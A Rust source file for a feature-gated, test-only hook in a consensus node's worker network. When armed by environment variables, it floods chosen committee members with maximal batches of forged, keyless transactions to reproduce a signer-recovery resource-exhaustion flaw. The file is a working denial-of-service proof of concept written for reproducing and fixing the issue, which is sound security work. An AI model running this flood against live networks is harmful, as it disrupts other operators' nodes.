//! Test-only reported-batch flood hook.
//!
//! Compiled only with the `report-flood-hook` cargo feature, so a normal build never contains it.
//! When armed by environment this committee member sends maximal [`WorkerRequest::ReportBatch`]
//! requests of forged transactions to chosen committee members, through the production
//! [`WorkerNetworkHandle::report_batch`] path, to reproduce on a live network the issue where one
//! member can make the others recover signers for as many reported batches as it likes.
//!
//! Each entry is a 10-byte legacy transaction with every field empty, v=27, r=1, s=1. It needs no
//! key: signer recovery succeeds and yields some address with no funds, and its gas limit is 0, so
//! the batch passes validation and the sender is never penalized. One request holds as many
//! entries as fit both the batch size cap and the message size cap (about 190,000). Each request
//! has a new sequence number, so its digest is new and the receiver's recent-batch cache never
//! skips it.
//!
//! Environment:
//! - `RL_REPORT_FLOOD=1` arms the flood. Unset, the node behaves normally.
//! - `RL_REPORT_TARGET_ADDRS=<a,b>` lists the execution addresses (lowercase hex) of the committee
//!   members to flood.
//! - `RL_REPORT_TRIGGER=<path>` is a switch prefix: the flood on a target runs only while the file
//!   `<path>-<target address>` exists, so a script controls the phases.
//! - `RL_REPORT_CONCURRENCY=<n>` is the number of requests kept in flight per target (default 16).
//! - `RL_REPORT_ENTRIES=<n>` caps entries per request below the natural fit (default: the maximum
//!   that fits), to flood at the gas-limit tx count a count-limited receiver still admits.

use super::{message::WorkerRequest, WorkerNetworkHandle};
use rayls_consensus_network::{error::NetworkError, OutboundFailure};
use rayls_infrastructure_types::{
    encode, max_batch_size, Address, Batch, BlsPublicKey, Bytes, Epoch, TaskSpawner, WorkerId,
};
use std::{
    path::PathBuf,
    sync::{
        atomic::{AtomicU64, Ordering},
        Arc,
    },
    time::Duration,
};
use tracing::{info, warn};

/// The forged entry: legacy transaction, all fields empty, v=27, r=1, s=1.
const FORGED_TX: [u8; 10] = [0xc9, 0x80, 0x80, 0x80, 0x80, 0x80, 0x80, 0x1b, 0x01, 0x01];

/// Outcome counters shared by every flood task of this node.
#[derive(Debug, Default)]
struct Counters {
    /// Requests the target validated and accepted.
    ok: AtomicU64,
    /// Requests the target refused as busy.
    busy: AtomicU64,
    /// Requests the target answered with an error.
    rejected: AtomicU64,
    /// Requests that got no answer within this node's libp2p request timeout (10 s).
    timed_out: AtomicU64,
    /// Requests whose stream the target closed without an answer, as it does when its own 10 s
    /// request timeout fires first.
    dropped: AtomicU64,
    /// Requests that failed for any other reason (connection refused or closed, unknown peer).
    failed: AtomicU64,
}

/// The forged batch for request `seq`, sealed so its digest matches.
fn forged_batch(
    transactions: Vec<Bytes>,
    epoch: Epoch,
    worker_id: WorkerId,
    seq: u64,
) -> rayls_infrastructure_types::SealedBatch {
    Batch {
        transactions,
        epoch,
        beneficiary: Address::ZERO,
        base_fee_per_gas: 0,
        worker_id,
        seq,
        received_at: None,
    }
    .seal_slow()
}

/// Arm the flood from environment and spawn its tasks. Does nothing unless `RL_REPORT_FLOOD=1`.
///
/// `committee` maps each member's execution address to its BLS key. The worker network is
/// respawned on each epoch, so this runs once per epoch on that epoch's live handle, `epoch`, and
/// this worker's `worker_id`.
pub(crate) fn maybe_spawn(
    handle: &WorkerNetworkHandle,
    spawner: &TaskSpawner,
    committee: Vec<(Address, BlsPublicKey)>,
    epoch: Epoch,
    worker_id: WorkerId,
) {
    if std::env::var("RL_REPORT_FLOOD").ok().as_deref() != Some("1") {
        return;
    }
    let wanted: Vec<String> = std::env::var("RL_REPORT_TARGET_ADDRS")
        .unwrap_or_default()
        .split(',')
        .map(|s| s.trim().to_lowercase())
        .filter(|s| !s.is_empty())
        .collect();
    let Ok(trigger) = std::env::var("RL_REPORT_TRIGGER") else {
        warn!(target: "worker::report_flood", "RL_REPORT_FLOOD set but RL_REPORT_TRIGGER missing; not flooding");
        return;
    };
    let concurrency: usize =
        std::env::var("RL_REPORT_CONCURRENCY").ok().and_then(|v| v.parse().ok()).unwrap_or(16);
    let targets: Vec<_> =
        committee.into_iter().filter(|(addr, _)| wanted.contains(&format!("{addr:#x}"))).collect();

    // each entry costs its bytes plus a one-byte length; keep a few bytes for the count prefix
    let envelope = encode(&WorkerRequest::ReportBatch {
        sealed_batch: forged_batch(vec![], epoch, worker_id, u64::MAX),
    })
    .len();
    let by_message =
        handle.max_rpc_message_size.saturating_sub(envelope + 4) / (FORGED_TX.len() + 1);
    let max_entries = by_message.min(max_batch_size(epoch) / FORGED_TX.len());
    // `RL_REPORT_ENTRIES` caps the batch below the natural fit, to flood at the gas-limit tx count a
    // count-limited receiver still admits (default: the maximum that fits).
    let entries = std::env::var("RL_REPORT_ENTRIES")
        .ok()
        .and_then(|v| v.parse::<usize>().ok())
        .map(|v| v.min(max_entries).max(1))
        .unwrap_or(max_entries);
    let txs = vec![Bytes::from_static(&FORGED_TX); entries];
    let request_bytes = encode(&WorkerRequest::ReportBatch {
        sealed_batch: forged_batch(txs.clone(), epoch, worker_id, u64::MAX),
    })
    .len();
    if request_bytes > handle.max_rpc_message_size {
        warn!(target: "worker::report_flood", request_bytes, "forged request over the message cap; not flooding");
        return;
    }
    info!(target: "worker::report_flood",
        targets = targets.len(), concurrency, entries, request_bytes, epoch, worker_id, %trigger,
        "REPORT FLOOD armed");

    let counters = Arc::new(Counters::default());
    let seq = Arc::new(AtomicU64::new(0));
    for (addr, bls) in targets {
        let switch = PathBuf::from(format!("{trigger}-{addr:#x}"));
        for _ in 0..concurrency {
            let (handle, txs, switch, counters, seq) =
                (handle.clone(), txs.clone(), switch.clone(), counters.clone(), seq.clone());
            spawner.spawn_task("report-flood", async move {
                loop {
                    if !switch.exists() {
                        tokio::time::sleep(Duration::from_millis(500)).await;
                        continue;
                    }
                    let n = seq.fetch_add(1, Ordering::Relaxed);
                    let batch = forged_batch(txs.clone(), epoch, worker_id, n);
                    // no app timeout: libp2p's 10 s request timeout ends a request
                    match handle.report_batch(bls, batch).await {
                        Ok(()) => {
                            counters.ok.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(NetworkError::PeerBusy) => {
                            counters.busy.fetch_add(1, Ordering::Relaxed);
                            tokio::time::sleep(Duration::from_millis(200)).await;
                        }
                        Err(NetworkError::RPCError(e)) => {
                            if counters.rejected.fetch_add(1, Ordering::Relaxed) % 100 == 0 {
                                warn!(target: "worker::report_flood", %addr, %e, "report flood request rejected");
                            }
                            tokio::time::sleep(Duration::from_millis(200)).await;
                        }
                        Err(NetworkError::Outbound(OutboundFailure::Timeout)) => {
                            counters.timed_out.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(NetworkError::Outbound(OutboundFailure::Io(e)))
                            if e.kind() == std::io::ErrorKind::UnexpectedEof =>
                        {
                            counters.dropped.fetch_add(1, Ordering::Relaxed);
                        }
                        Err(e) => {
                            if counters.failed.fetch_add(1, Ordering::Relaxed) % 100 == 0 {
                                warn!(target: "worker::report_flood", %addr, %e, "report flood request failed");
                            }
                            tokio::time::sleep(Duration::from_millis(200)).await;
                        }
                    }
                }
            });
        }
    }
    spawner.spawn_task("report-flood-progress", async move {
        loop {
            tokio::time::sleep(Duration::from_secs(10)).await;
            info!(target: "worker::report_flood",
                ok = counters.ok.load(Ordering::Relaxed),
                busy = counters.busy.load(Ordering::Relaxed),
                rejected = counters.rejected.load(Ordering::Relaxed),
                timed_out = counters.timed_out.load(Ordering::Relaxed),
                dropped = counters.dropped.load(Ordering::Relaxed),
                failed = counters.failed.load(Ordering::Relaxed),
                entries,
                "REPORT FLOOD progress");
        }
    });
}
